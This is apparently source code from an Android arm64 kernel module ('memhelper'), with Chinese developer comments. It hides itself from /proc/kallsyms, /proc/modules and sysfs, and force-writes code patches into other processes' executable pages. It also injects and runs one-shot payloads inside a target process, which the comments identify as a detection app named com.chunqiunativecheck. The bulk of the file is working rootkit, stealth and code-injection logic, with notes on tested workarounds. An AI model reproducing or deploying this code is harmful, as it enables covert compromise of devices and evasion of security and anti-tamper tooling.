/*
 * ================== kallsyms 模块名抹除 ==================
 *
 * /proc/kallsyms 的每一行都从 kernel/kallsyms.c 的 s_show() 出来：
 *
 *   if (iter->module_name[0])
 *       seq_printf(m, "%px %c %s\t[%s]\n", ..., iter->name, iter->module_name);
 *   else
 *       seq_printf(m, "%px %c %s\n", ..., iter->name);
 *
 * 所以把 iter->module_name[0] 置 0 就能让 `[memhelper]` 后缀消失。
 *
 * struct kallsym_iter 布局（5.10.236）：
 *   loff_t pos, pos_arch_end, pos_mod_end, pos_ftrace_mod_end, pos_bpf_end;  (0x00..0x27)
 *   unsigned long value;  (0x28)
 *   unsigned int nameoff; (0x30)
 *   char type;            (0x34)
 *   char name[KSYM_NAME_LEN];         (0x38, 128)
 *   char module_name[MODULE_NAME_LEN];(0xB8, 64)
 * s_show 的第二个参数 p 就是 iter。
 */
#define KSYM_ITER_MODNAME_OFF 0xB8UL

static bool ksym_strip_on;   /* 默认关：s_show 路线已证伪（见下） */

static int mh_kr_ksym_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	unsigned long iter = regs->regs[1];
	unsigned long *slot = (unsigned long *)ri->data;
	char *modname;

	slot[0] = 0;
	if (!ksym_strip_on || !iter)
		return 1;

	modname = (char *)(iter + KSYM_ITER_MODNAME_OFF);
	if (modname[0] != 'f' || modname[1] != 's' || modname[2] != 'd' ||
	    modname[3] != 'k' || modname[4] != 'm' || modname[5] != 'o' ||
	    modname[6] != 'd' || modname[7] != 0)
		return 1;

	modname[0] = 0;          /* 让 s_show 走 else 分支 */
	slot[0] = iter;          /* ret 里恢复 */
	ksym_hits++;
	return 0;
}

static int mh_kr_ksym_ret(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	unsigned long *slot = (unsigned long *)ri->data;
	char *modname;

	(void)regs;
	if (!slot || !slot[0])
		return 0;
	modname = (char *)(slot[0] + KSYM_ITER_MODNAME_OFF);
	memcpy(modname, "memhelper", 8);   /* 恢复，供下一次迭代 */
	slot[0] = 0;
	return 0;
}

static struct kretprobe kr_ksym = {
	.kp = { .symbol_name = "s_show" },
	/*
	 * 实测记录（别重复试）：
	 *  - s_show 本体：注册成功，entry_handler 零触发
	 *  - s_show.cfi_jt：注册直接 -22（.cfi_jt 段不可 kprobe）
	 * 结论：/proc/kallsyms 的行输出路径不是走 s_show 的间接调用。
	 * 本开关保留但默认关闭，功能待另想办法。
	 */
	.entry_handler = NULL,
	.handler = NULL,
	.maxactive = 64,
	.data_size = 8,
};

static int mh_ksym_install(void)
{	int ret;

	/* 路线已证伪，直接拒，不去碰内核 */
	if (!ksym_strip_on) {
		pr_info("%s: ksym strip disabled (path disproved)\n", TAG);
		return -1;
	}

	kr_ksym.entry_handler = mh_kr_ksym_entry;
	kr_ksym.handler = mh_kr_ksym_ret;
	ret = register_kretprobe(&kr_ksym);
	if (ret) {
		pr_err("%s: kretprobe s_show %d (give up)\n", TAG, ret);
		/*
		 * 失败必须把钩子清掉：否则后续 unregister_kretprobe() 会去操作
		 * 一个带无效 handler 的结构（本机踩过，设备重启）。
		 */
		kr_ksym.entry_handler = NULL;
		kr_ksym.handler = NULL;
		return ret;
	}
	ksym_armed = true;
	pr_info("%s: kallsyms strip armed, modname_off=%lx\n",
		TAG, KSYM_ITER_MODNAME_OFF);
	return 0;
}

static void mh_ksym_remove(void)
{
	if (!ksym_armed)
		return;
	unregister_kretprobe(&kr_ksym);
	kr_ksym.entry_handler = NULL;
	kr_ksym.handler = NULL;
	ksym_armed = false;
	pr_info("%s: ksym strip removed (hits=%lu)\n", TAG, ksym_hits);
}

static int mh_report_delivered(void)
{
	return g_priv_delivered;
}

/*
 * ================== /proc/modules 行过滤 ==================
 *
 * fs/proc/modules.c 的 m_show(struct seq_file *m, void *p) 负责拼每一行：
 *     seq_printf(m, "%s %u", mod->name, mod->core_layout.size);
 * 机制与 maps 完全一致：seq_read_iter() 里 m->op->show() 返回后，若
 * m->count 仍是本次调用前的值，就 p = next() 跳过，一个字节都不写。
 * 所以在 m_show 返回点把 count 退回「本次写入起点」，整行消失。
 *
 * 挂点选择（本机 kallsyms 实测）：m_show @ ffffffdf3a4ac740，紧邻
 * modules_open / find_module，属 fs/proc/modules.c 那一组；另有
 * m_show.15654 在 seq_file.c 旁边（别的文件），不要挂错。
 *
 * 判定不看 struct module 布局：entry 记 (m, count_at_entry)，ret 里比较
 * seq_file.buf[from..] 是否以本模块名开头且紧跟空格。模块名换掉也有效。
 */
static bool modhide_on;
static unsigned long mod_entered;
static unsigned long mod_entered_jt;
static unsigned long mod_hidden;

static int mh_kr_mod_pre(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	unsigned long m = regs->regs[0];
	unsigned long *slot = (unsigned long *)ri->data;

	slot[0] = 0;
	slot[1] = 0;
	mod_entered++;
	if (!modhide_on || !m)
		return 1;

	slot[0] = m;
	slot[1] = *(unsigned long *)(m + SEQ_COUNT_OFF);   /* 本次写入起点 */
	return 0;
}

static int mh_kr_modj_pre(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	unsigned long m = regs->regs[0];
	unsigned long *slot = (unsigned long *)ri->data;

	slot[0] = 0;
	slot[1] = 0;
	mod_entered_jt++;
	if (!modhide_on || !m)
		return 1;

	slot[0] = m;
	slot[1] = *(unsigned long *)(m + SEQ_COUNT_OFF);
	return 0;
}

static int mh_kr_mod_ret(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	unsigned long *slot = (unsigned long *)ri->data;
	unsigned long m = slot[0], from = slot[1], cnt;
	const char *nm = THIS_MODULE->name;
	char *buf;
	int n = 0;

	(void)regs;
	slot[0] = 0;
	if (!m)
		return 0;

	cnt = *(unsigned long *)(m + SEQ_COUNT_OFF);
	if (cnt <= from || cnt > (1UL << 20))
		return 0;

	while (nm[n])
		n++;
	if (!n || from + (unsigned long)n >= cnt)
		return 0;

	/*
	 * struct seq_file { char *buf; size_t size; size_t from; size_t count; ... }
	 * buf 是**偏移 0 处存的那个指针**，不是结构体本身的地址——早先写成
	 * `buf = (char *)m` 导致比较永远不匹配，modhits 里 hidden 恒为 0
	 * （实测 entered=50 / jt=25 双双命中而 hidden=0）。
	 */
	buf = *(char **)m;
	if (!buf)
		return 0;

	if (memcmp(buf + from, nm, n) != 0 || buf[from + n] != ' ')
		return 0;

	*(unsigned long *)(m + SEQ_COUNT_OFF) = from;   /* 整行撤回 */
	mod_hidden++;
	return 0;
}

static struct kretprobe kr_mod = {
	.kp = { .symbol_name = "m_show" },
	.entry_handler = NULL,
	.handler = NULL,
	.maxactive = 64,
	.data_size = 16,
};

/*
 * m_show 是**间接调用**的目标（seq_read_iter 里 m->op->show(m, p)），
 * 与 show_map_vma 那种"被同文件直接调用"不同：CFI 内核对函数取址时会
 * 落到 .cfi_jt 别名，所以本体可能零命中、必须挂 .cfi_jt。
 * 两个都装、分开计数，一次上机就能读出哪个是真实调用目标。
 */
static struct kretprobe kr_modj = {
	.kp = { .symbol_name = "m_show.cfi_jt" },
	.entry_handler = NULL,
	.handler = NULL,
	.maxactive = 64,
	.data_size = 16,
};

static bool modhide_jt_on;

static unsigned long mh_mod_hits(void)
{
	return (mod_hidden & 0xffffUL) |
	       ((mod_entered & 0x7fUL) << 16) |
	       ((mod_entered_jt & 0x7fUL) << 23);
}

static int mh_mod_install(void)
{
	int ret, ret2;

	if (modhide_on)
		return 0;

	kr_mod.entry_handler = mh_kr_mod_pre;
	kr_mod.handler = mh_kr_mod_ret;
	ret = register_kretprobe(&kr_mod);
	if (ret) {
		pr_err("%s: kretprobe m_show %d\n", TAG, ret);
		kr_mod.entry_handler = NULL;
		kr_mod.handler = NULL;
	} else {
		pr_info("%s: m_show probe ok (addr=%px)\n", TAG, (void *)kr_mod.kp.addr);
	}

	kr_modj.entry_handler = mh_kr_modj_pre;
	kr_modj.handler = mh_kr_mod_ret;
	ret2 = register_kretprobe(&kr_modj);
	if (ret2) {
		pr_err("%s: kretprobe m_show.cfi_jt %d\n", TAG, ret2);
		kr_modj.entry_handler = NULL;
		kr_modj.handler = NULL;
	} else {
		modhide_jt_on = true;
		pr_info("%s: m_show.cfi_jt probe ok (addr=%px)\n", TAG,
			(void *)kr_modj.kp.addr);
	}

	if (ret && ret2)
		return ret;          /* 两条都失败：如实上报，不重试 */

	modhide_on = true;
	pr_info("%s: /proc/modules filter armed (body=%d jt=%d)\n",
		TAG, !ret, !ret2);
	return 0;
}

static void mh_mod_remove(void)
{
	int i = 0;

	if (!modhide_on && !modhide_jt_on)
		return;
	if (modhide_on) {
		unregister_kretprobe(&kr_mod);
		kr_mod.entry_handler = NULL;
		kr_mod.handler = NULL;
		modhide_on = false;
		i++;
	}
	if (modhide_jt_on) {
		unregister_kretprobe(&kr_modj);
		kr_modj.entry_handler = NULL;
		kr_modj.handler = NULL;
		modhide_jt_on = false;
		i++;
	}
	pr_info("%s: /proc/modules filter removed (%d probes, entered=%lu/%lu hidden=%lu)\n",
		TAG, i, mod_entered, mod_entered_jt, mod_hidden);
}

/*
 * ================== /sys/module/<name> ==================
 *
 * /sys/module/memhelper 是 module 的 kobject（THIS_MODULE->mkobj.kobj）在
 * sysfs 里的目录项，与 modules 链表、kallsyms 是三条独立路径——摘链管不到它。
 *
 * 走 kobject_del：把目录从 sysfs 摘掉（kernfs 节点递归移除，含 holders /
 * parameters / sections 等子项）。kobject_del 幂等：内部 sysfs_remove_dir()
 * 对 kobj->sd == NULL 直接返回，所以模块正常卸载时 mod_sysfs_teardown 再调
 * 一次也安全，不会二次释放。
 *
 * 恢复用 kobject_add（parent 仍是 module_kset，名字取 THIS_MODULE->name）。
 * 恢复失败不算致命——卸载路径不依赖这个目录存在。
 */
static bool sysfs_hidden;

static int mh_sysfs_hide(int on)
{
	struct kobject *kobj = &THIS_MODULE->mkobj.kobj;
	int ret;

	if (on) {
		if (sysfs_hidden)
			return 0;
		kobject_del(kobj);
		sysfs_hidden = true;
		pr_info("%s: sysfs dir removed (name=%s)\n", TAG, THIS_MODULE->name);
		return 0;
	}

	if (!sysfs_hidden)
		return 0;
	ret = kobject_add(kobj, kobj->parent, "%s", THIS_MODULE->name);
	pr_info("%s: sysfs dir re-add ret=%d\n", TAG, ret);
	if (!ret)
		sysfs_hidden = false;
	return ret;
}

/*
 * 目标页的 I-cache 一致性（2026-12-12 真机实测：**不怎么刷就不生效**）
 *
 * 实测证据（lab/patchtgt，靶标自己打印自己的代码字节）：
 *   补丁后：目标进程读自己入口 8 字节 = d65f03c052800540  （mov w0,#0x2a; ret）
 *   补丁后：目标实际返回值 r=7                            （CPU 还在执行旧指令）
 *   dmesg : PATCH write done=1
 * ⇒ 字节确实落到目标的映射里，但 **icache 没失效**，CPU 继续取旧指令。
 *   旧规则里「access_process_vm 写路径已代刷 icache」在本机不成立。
 *
 * 解法（依据本机 `__ksymtab_*` 实测）：
 *   * `__flush_icache_range`（旧名，设备内核实际导出的那个，符号名与头文件里的新名不一致）；
 *     它跑 dc clean+inval 到 PoU + ic inval 到 PoU（都是广播式），所以**只在本 CPU 调一次即可**；
 *     再补一个 `kick_all_cpus_sync()`（导出）让其它 CPU 走 context sync。
 *   * 它要的是**内核线性映射 VA**，所以我们得先把用户地址变成 struct page：
 *     `down_read_trylock`（导出，是真函数） + `get_user_pages_remote`（导出）→ `page_to_phys` + `__va`。
 *     （内核自己给用户映射刷 icache 时也是用 `page_address(page)` 这种线性 VA，见
 *      arch/arm64/mm/flush.c 的 `sync_icache_aliases` 调用点。）
 *   * `up_read` / `__put_page` / `mmput` / `get_task_mm` 都已导出。
 *   * 本机 `struct mm_struct` 用的字段名是 **`mmap_lock`**（Android 5.10 已回移重命名），
 *     不是主线 5.10 的 `mmap_sem`——首轮编译报 "no member named 'mmap_sem'" 才发现的。
 *
 * 不能用 `mmap_read_lock()`：它展开出的 `rwsem_down_read_slowpath` 本机**未导出**，
 * insmod 会直接 Unknown symbol。所以用 trylock + 有限次自旋（拿不到就报 EAGAIN，不静默略过）。
 */
/*
 * 刷 icache：**全自包含，不依赖任何内核符号**
 *
 * 为什么不调内核的：
 *   1) 头文件里的 `flush_icache_range()` 展开成 `caches_clean_inval_pou()`，而**设备内核里
 *      根本没有这个符号**（`sym=0`）→ insmod 报 Unknown symbol。
 *   2) 设备导出的是旧名 `__flush_icache_range`，但它只是 `ic ivau`（按 VA 失效），
 *      而 AOSP 自己在 `arch/arm64/mm/flush.c:sync_icache_aliases()` 里写得很清楚：
 *        `if (icache_is_aliasing()) { dcache_clean_pou(); icache_inval_all_pou(); }`
 *      —— **I-cache 是 VIPT aliasing 时按 VA 失效不够，必须 `ic ialluis` 全刷**。
 *      实测正好如此：用 `__flush_icache_range` 刷完，目标自己读到的是新字节，但执行仍旧指令。
 *   3) 所以按 `sync_icache_aliases` 的 aliasing 分支来：dc clean 到 PoU → ic ialluis → dsb/isb。
 *      `ic ialluis` 是内共享域广播，一次就失效所有 PE 的 I-cache，不需要逐地址、也不需要 IPI。
 */
static void mh_flush_icache_kva(unsigned long kva, unsigned int len)
{
	unsigned long a, end = kva + len;
	unsigned long step = cache_line_size();	/* arm64 = L1_CACHE_BYTES = 64 */

	if (!step)
		step = 64;

	/* 1) D-cache clean 到 PoU，否则别的 PE 取指时读到的还是旧内存 */
	for (a = kva & ~(step - 1); a < end; a += step)
		asm volatile("dc\tcvau, %0" :: "r" (a) : "memory");
	asm volatile("dsb\tish" ::: "memory");

	/* 2) I-cache 全刷（内共享域广播）+ 上下文同步事件 */
	asm volatile("ic\tialluis" ::: "memory");
	asm volatile("dsb\tish" ::: "memory");
	asm volatile("isb" ::: "memory");
}

int mh_flush_icache(int pid, unsigned long addr, unsigned int len)
{
	struct pid *p;
	struct task_struct *t;
	struct mm_struct *mm;
	struct page *pg = NULL;
	unsigned long off, kva;
	int i, ret = -ESRCH;
	long gup;

	if (!len)
		return 0;
	p = find_get_pid(pid);
	if (!p)
		return -ESRCH;
	t = pid_task(p, PIDTYPE_PID);
	if (!t) {
		put_pid(p);
		return -ESRCH;
	}
	mm = get_task_mm(t);
	if (!mm) {
		put_pid(p);
		return -EINVAL;
	}

	for (i = 0; i < 200; i++) {
		if (down_read_trylock(&mm->mmap_lock))
			break;
		cpu_relax();
	}
	if (i == 200) {
		pr_warn("%s: icache flush: mmap_sem busy, skip %lx\n", TAG, addr);
		ret = -EAGAIN;
		goto out;
	}

	gup = get_user_pages_remote(mm, addr & PAGE_MASK, 1, 0, &pg, NULL, NULL);
	up_read(&mm->mmap_lock);
	if (gup != 1) {
		pr_warn("%s: icache flush: gup %lx -> %ld\n", TAG, addr, gup);
		ret = -EFAULT;
		goto out;
	}

	off = addr & ~PAGE_MASK;
	kva = (unsigned long)__va(page_to_phys(pg)) + off;
	mh_flush_icache_kva(kva, len);
	/* 再让其它 CPU 走一次 context synchronization 事件（导出符号，别用头文件里的 inline） */
	kick_all_cpus_sync();

	/*
	 * 释放 GUP 拿到的那个引用。**必须自己先减引用再 __put_page**：
	 * `__put_page()` 不测试引用计数，它假定调用者刚刚把计数减到 0，内部直接
	 * __page_cache_release + free_unref_page。
	 * 2026-12-12 实测教训：直接调 `__put_page(pg)` 把**还被目标映着的页**释放了，
	 * 174 ms 后在无关 task 上 `kernel BUG at lib/list_debug.c:55`
	 * （`__list_del_entry_valid`，LRU 链表损坏）→ 整机重启。
	 * 这里用 `page_ref_dec_and_test()`（纯 inline）+ 条件 `__put_page`，等价于 put_page()。
	 * 不用 put_page() 本体：它是 static inline，内含 devmap/compound 分支，容易带出新的
	 * 未导出符号。
	 */
	if (page_ref_dec_and_test(pg))
		__put_page(pg);
	mh_icache_hits++;
	ret = 0;
out:
	mmput(mm);
	put_pid(p);
	return ret;
}

/* 跨 mm 读写：任意上下文都能用（不要求跑在目标进程里）。
 *
 * 符号实测（2026-12-12，`__ksymtab_*` 计数）：access_process_vm 已导出。
 *
 * **原型以本机内核头为准**（首轮云端编译时实测报错）：
 *   5.10 `include/linux/mm.h`:
 *     extern int access_process_vm(struct task_struct *tsk, unsigned long addr,
 *                                  void *buf, int len, unsigned int gup_flags);
 *   —— 收的是 `struct task_struct *`，不是 mm_struct；它内部自己 get_task_mm/mmput。
 *   （`__access_remote_vm` 才收 mm_struct，但本机未导出。）
 *
 * 写只读私有映射（r-x 代码页、rodata）必须带 FOLL_FORCE|FOLL_WRITE：会 COW 成
 * 可写脏页。但**它不会帮你刷 icache**——改代码后必须另外调 mh_flush_icache()。
 */
int mh_xmm(int pid, unsigned long addr, void *buf, int len, int write)
{
	struct pid *p;
	struct task_struct *t;
	int n;
	p = find_get_pid(pid);
	if (!p)
		return -ESRCH;
	t = pid_task(p, PIDTYPE_PID);
	if (!t) {
		put_pid(p);
		return -ESRCH;
	}
	n = access_process_vm(t, addr, buf, len,
			      write ? (FOLL_FORCE | FOLL_WRITE) : 0);
	put_pid(p);
	return n;
}

/* restore=0：把登记的新字节写进目标；restore=1：写回原字节 */
static int mh_patch_apply(int restore)
{
	int i, done = 0;

	for (i = 0; i < mh_patch_cnt; i++) {
		struct mh_patch *p = &mh_patches[i];
		int n;

		if (!p->len || !p->addr)
			continue;

		if (restore) {
			if (!p->applied)
				continue;
			n = mh_xmm(mh_patch_tpid, p->addr, p->orig, p->len, 1);
			if (n == p->len) {
				mh_flush_icache(mh_patch_tpid, p->addr, p->len);
				p->applied = 0;
				done++;
			} else {
				pr_warn("%s: patch restore %lx -> %d\n",
					TAG, p->addr, n);
			}
			continue;
		}

		if (p->applied)
			continue;

		n = mh_xmm(mh_patch_tpid, p->addr, p->orig, p->len, 0);
		if (n != p->len) {
			pr_warn("%s: patch read %lx -> %d\n", TAG, p->addr, n);
			memset(p->orig, 0, sizeof(p->orig));
			continue;
		}
		n = mh_xmm(mh_patch_tpid, p->addr, p->newb, p->len, 1);
		if (n != p->len) {
			pr_warn("%s: patch write %lx -> %d\n", TAG, p->addr, n);
			memset(p->orig, 0, sizeof(p->orig));
			continue;
		}
		/* 不刷 icache 就写不生效：目标自己读得到新字节，但 CPU 还执行旧指令 */
		mh_flush_icache(mh_patch_tpid, p->addr, p->len);
		p->applied = 1;
		mh_patch_hits++;
		done++;
	}

	pr_info("%s: PATCH %s done=%d cnt=%d pid=%d\n", TAG,
		restore ? "restore" : "write", done, mh_patch_cnt, mh_patch_tpid);
	return done;
}

/* ioctl 21：arg = struct mh_patch_req __user *；登记后立即写入（不靠命中） */
static int mh_patch_set(unsigned long uptr)
{
	struct mh_patch_req req;
	struct mh_patch *p;

	if (!uptr || copy_from_user(&req, (void __user *)uptr, sizeof(req)))
		return -EFAULT;
	if (!req.pid || !req.addr || !req.len || req.len > mh_PATCH_LEN)
		return -EINVAL;
	if (mh_patch_cnt >= mh_MAX_PATCH)
		return -ENOSPC;

	p = &mh_patches[mh_patch_cnt];
	memset(p, 0, sizeof(*p));
	p->addr = (unsigned long)req.addr;
	p->len  = req.len;
	if (req.buf && copy_from_user(p->newb, (void __user *)req.buf, req.len))
		return -EFAULT;

	mh_patch_cnt++;
	mh_patch_tpid = (int)req.pid;
	pr_info("%s: patch reg addr=%lx len=%u pid=%d cnt=%d\n",
		TAG, p->addr, p->len, mh_patch_tpid, mh_patch_cnt);
	return mh_patch_apply(0);
}

static int mh_patch_cmd(unsigned int nr, unsigned long arg)
{
	int i, applied = 0;

	switch (nr) {
	case 21:	/* PATCHSET：登记 + 立刻写入 */
		return mh_patch_set(arg);
	case 22:	/* PATCHRESTORE：立刻写回原字节 */
		return mh_patch_apply(1);
	case 23:	/* PATCHSTAT：(cnt<<24)|(applied<<16)|(hits&0xffff) */
		for (i = 0; i < mh_patch_cnt; i++)
			if (mh_patches[i].applied)
				applied++;
		return (int)(((mh_patch_cnt & 0xff) << 24) |
			     ((applied & 0xff) << 16) |
			     ((int)(mh_patch_hits & 0xffff)));
	case 24:	/* ICACHEHITS：icache 刷成功次数 */
		return (int)(mh_icache_hits & 0x7fffffff);
	default:		/* 25 留给 M3 的载荷上传 */
		return -ENOTTY;
	}
}

/* ---- 旧版（task_work 写入）已废弃，保留对照 ---- */
#if 0
/* 补丁工作项：跑在目标进程的 task_work 里（可睡眠、有 current->mm） */
static void mh_patch_work_cb(struct callback_head *head)
{
	struct mh_pw *w = container_of(head, struct mh_pw, head);
	int i, done = 0, back = 0;

	if (!current->mm || current->pid != mh_patch_tpid) {
		kfree(w);
		return;
	}

	for (i = 0; i < mh_patch_cnt; i++) {
		struct mh_patch *p = &mh_patches[i];

		if (!p->len || !p->addr)
			continue;

		if (mh_patch_restore_req) {
			if (!p->applied)
				continue;
			if (!copy_to_user((void __user *)p->addr, p->orig, p->len)) {
				p->applied = 0;
				back++;
			}
			continue;
		}

		if (p->applied)
			continue;

		/* 先读原字节（同一个 mm，合法），再写新字节 */
		if (copy_from_user(p->orig, (void __user *)p->addr, p->len)) {
			pr_warn("%s: patch read orig %lx failed\n", TAG, p->addr);
			continue;
		}
		if (copy_to_user((void __user *)p->addr, p->newb, p->len)) {
			pr_warn("%s: patch write %lx failed (不可写页？需要 M2 置 VM_WRITE)\n",
				TAG, p->addr);
			memset(p->orig, 0, sizeof(p->orig));
			continue;
		}
		p->applied = 1;
		mh_patch_hits++;
		done++;
	}

	if (mh_patch_restore_req)
		mh_patch_restore_req = false;
	else
		mh_patch_pending = false;

	pr_info("%s: PATCH applied=%d restored=%d in %s[%d]\n",
		TAG, done, back, current->comm, current->pid);
	kfree(w);
}

/* 与 mh_queue_work 同一套手工插链（task_work_add 未导出），但回调不同 */
static int mh_patch_queue(struct task_struct *t)
{
	struct mh_pw *w;
	struct callback_head *old;

	w = kzalloc(sizeof(*w), GFP_ATOMIC);
	if (!w)
		return -ENOMEM;
	w->head.func = mh_patch_work_cb;

	do {
		old = READ_ONCE(t->task_works);
		WRITE_ONCE(w->head.next, old);
	} while (cmpxchg(&t->task_works, old, &w->head) != old);

	set_tsk_thread_flag(t, TIF_NOTIFY_RESUME);
	return 0;
}

/* ioctl 21/22/23：登记补丁 / 请求还原 / 读状态。跑在调用者（memd）上下文，
 * 所以这里的 copy_from_user 读的是调用者自己的缓冲区。 */
static int mh_patch_set(unsigned long uptr)
{
	struct mh_patch_req req;
	struct mh_patch *p;

	if (!uptr || copy_from_user(&req, (void __user *)uptr, sizeof(req)))
		return -EFAULT;
	if (!req.pid || !req.addr || !req.len || req.len > mh_PATCH_LEN)
		return -EINVAL;
	if (mh_patch_cnt >= mh_MAX_PATCH)
		return -ENOSPC;

	p = &mh_patches[mh_patch_cnt];
	memset(p, 0, sizeof(*p));
	p->addr = (unsigned long)req.addr;
	p->len  = req.len;
	if (req.buf && copy_from_user(p->newb, (void __user *)req.buf, req.len))
		return -EFAULT;

	mh_patch_cnt++;
	mh_patch_tpid = (int)req.pid;
	mh_patch_pending = true;
	pr_info("%s: patch reg addr=%lx len=%u pid=%d cnt=%d\n",
		TAG, p->addr, p->len, mh_patch_tpid, mh_patch_cnt);
	return 0;
}

static int mh_patch_cmd(unsigned int nr, unsigned long arg)
{
	int i, applied = 0;

	switch (nr) {
	case 21:   /* PATCHSET：arg = struct mh_patch_req __user * */
		return mh_patch_set(arg);
	case 22:   /* PATCHRESTORE：下一次命中目标时写回原字节 */
		mh_patch_restore_req = true;
		return 0;
	case 23:   /* PATCHSTAT：(cnt<<24)|(applied<<16)|(pending<<8) */
		for (i = 0; i < mh_patch_cnt; i++)
			if (mh_patches[i].applied)
				applied++;
		return (int)(((mh_patch_cnt & 0xff) << 24) |
			     ((applied & 0xff) << 16) |
			     ((mh_patch_pending ? 1 : 0) << 8));
	default:
		return -ENOTTY;
	}
}

#endif /* 旧版 task_work 补丁写入（已被 mh_xmm 版取代） */

static int mh_queue_work(struct task_struct *t)
{
	struct mh_work *w;
	struct callback_head *old;

	w = kzalloc(sizeof(*w), GFP_ATOMIC);
	if (!w)
		return -ENOMEM;
	w->head.func = mh_work_cb;

	do {
		old = READ_ONCE(t->task_works);
		WRITE_ONCE(w->head.next, old);
	} while (cmpxchg(&t->task_works, old, &w->head) != old);

	/*
	 * 关键：task_work_add() 内部除了插链还会 set_notify_resume()，
	 * 否则 exit_to_user_mode_loop 看不到 TIF_NOTIFY_RESUME，永远不调
	 * task_work_run()——只插链的话回调永远不会执行（本机实测过）。
	 */
	set_tsk_thread_flag(t, TIF_NOTIFY_RESUME);

	return 0;
}

static int mh_kp_pre(struct kprobe *p, struct pt_regs *regs)
{
	if (!target_pid || current->pid != target_pid)
		return 0;

	/* 先看看有没有待回收的结果：在本上下文（= 目标 mm）读 */
	mh_collect_in_target();

	if (cmpxchg(&fired, 0, 1))
		return 0;

	pr_info("%s: kprobe hit pid=%d comm=%s\n", TAG, current->pid, current->comm);
	mh_queue_work(current);
	return 0;
}

/*
 * 在**目标进程上下文**里读 payload 结果：current->mm 就是目标 mm，
 * copy_from_user 一定能成。用另一个 kprobe 挂点（同一个 target_pid）
 * 在下一次命中时执行。
 */
static void mh_collect_in_target(void)
{
	void __user *addr = (void __user *)mh_exec_addr;
	unsigned long res[mh_PAYLOAD_LEN / 8];
	int i;

	if (!mh_exec_pending || mh_result_ready)
		return;
	if (current->pid != mh_exec_tpid)
		return;

	memset(res, 0, sizeof(res));
	if (copy_from_user(res, addr, mh_PAYLOAD_LEN)) {
		pr_warn("%s: collect: copy_from_user %lx failed (in target ctx)\n",
			TAG, mh_exec_addr);
		return;
	}

	for (i = 0; i < mh_PAYLOAD_LEN / 8; i++)
		mh_result_slots[i] = res[i];
	mh_result_ready = true;
	pr_info("%s: COLLECTED in %s[%d] addr=%lx slots=%d\n", TAG,
		current->comm, current->pid, mh_exec_addr,
		mh_PAYLOAD_LEN / 8);
	for (i = 0; i < mh_PAYLOAD_LEN / 8; i++)
		pr_info("%s:   [%d] %016lx\n", TAG, i, res[i]);

	/*
	 * 读回即回收。payload 是一次性执行体，早已 br 回原 pc，
	 * 此刻 `current` 就是目标 task，current->mm 就是目标 mm，
	 * 在 syscall 入口上下文调 vm_munmap 是安全的（可睡眼）。
	 *
	 * 不回收的后果是**实测过的**，不是理论风险：模块重载/换版本后，
	 * 隐藏登记随模块一起消失，那些 RWX 页就赤裸裸留在目标进程 maps 里。
	 * （实测：手册重启后 magic 进程里两个旧页 6050d0d000 / 608910d000 就是这样暴露的，
	 * 新版模块只认得住自己刚建的那一页。）
	 */
	if (vm_munmap(mh_exec_addr, mh_PAYLOAD_LEN) == 0) {
		mh_page_reclaimed = true;
		pr_info("%s: PAGE RECLAIMED %lx len=%d\n", TAG,
			mh_exec_addr, mh_PAYLOAD_LEN);
	} else {
		pr_warn("%s: vm_munmap %lx failed, keep hide entry\n", TAG,
			mh_exec_addr);
	}
}

/*
 * 投递入点候选：必须是**目标进程自己会频繁调用**的 syscall。
 * 早先绑死 __arm64_sys_ioctl，实测春秋检测器（com.chunqiunativecheck）
 * 启动后 wchan 一直是 do_epoll_wait / futex，根本不发 ioctl → 永远注入不进去。
 * epoll_pwait 是所有安卓 UI 线程的阻塞点，命中率最高；ioctl 留作回退。
 */
static const char * const mh_entry_syms[] = {
	"__arm64_sys_epoll_pwait",
	"__arm64_sys_ioctl",
};

static int mh_arm(int pid)
{
	int ret = -EINVAL;
	unsigned int i;

	if (kp_armed) {
		target_pid = pid;
		fired = 0;
		return 0;
	}
	target_pid = pid;
	fired = 0;
	kp.pre_handler = mh_kp_pre;
	for (i = 0; i < ARRAY_SIZE(mh_entry_syms); i++) {
		kp.symbol_name = mh_entry_syms[i];
		ret = register_kprobe(&kp);
		if (!ret)
			break;
		pr_err("%s: register_kprobe on %s -> %d\n", TAG,
			mh_entry_syms[i], ret);
	}
	if (ret) {
		target_pid = 0;
		return ret;
	}
	kp_armed = true;
	pr_info("%s: kprobe armed on %s, target pid=%d\n", TAG, kp.symbol_name, pid);
	return 0;
}

static void mh_disarm(void)
{
	if (kp_armed) {
		unregister_kprobe(&kp);
		kp_armed = false;
	}
	target_pid = 0;
}

/* ---- 投递通路自检：anon inode + fd_install ---- */
static struct mh_priv *g_priv;

static int mh_probe_delivery(void)
{
	struct mh_priv *priv;
	struct file *file;
	int fd;

	priv = kzalloc(sizeof(*priv), GFP_KERNEL);
	if (!priv)
		return -ENOMEM;
	priv->magic = MH_MAGIC;
	priv->probe_fd = -1;

	file = anon_inode_getfile(MH_ANON_TAG, &mh_fops, priv, O_RDWR);
	if (IS_ERR(file)) {
		int err = PTR_ERR(file);

		pr_err("%s: anon_inode_getfile failed %d\n", TAG, err);
		kfree(priv);
		return err;
	}

	fd = get_unused_fd_flags(O_CLOEXEC);
	if (fd < 0) {
		pr_err("%s: get_unused_fd_flags failed %d\n", TAG, fd);
		fput(file);
		kfree(priv);
		return fd;
	}

	fd_install(fd, file);
	priv->probe_fd = fd;
	g_priv = priv;
	pr_info("%s: anon fd installed fd=%d file=%px priv=%px\n",
		TAG, fd, file, priv);
	return fd;
}

/*
 * ========================================================================
 *  热投递（N1）：让**新起的 mhctl 进程**也能拿到已加载模块的 fd
 * ========================================================================
 *
 * 为什么需要：一次性进程退出后 anon fd 随进程消失，此后没有任何用户态进
 * 程能 ioctl 模块 —— 于是「改配置」只能重启设备。而摘链 + 移 sysfs 又必
 * 须保留（实测：不摘链 /proc/kallsyms 露 456 行；移了 sysfs 再 rmmod 会在
 * kernfs_remove_by_name_ns 崩机）。所以第三条路：**内核主动把 fd 投进
 * 新进程**。
 *
 * 做法：
 *   - init 时预建一个 anon file，全程持 1 个引用（可以睡，安全）；
 *   - kprobe 挂在 __arm64_sys_openat 的**函数本体**（不是 .cfi_jt）；
 *   - 只有 current->comm == "mhctl" 时才动手，且同一 pid 只投一次；
 *   - handler 里只做 get_unused_fd_flags + get_file + fd_install —— 全是
 *     原子操作，不在 kprobe（禁抢占）上下文里睡眠。
 *
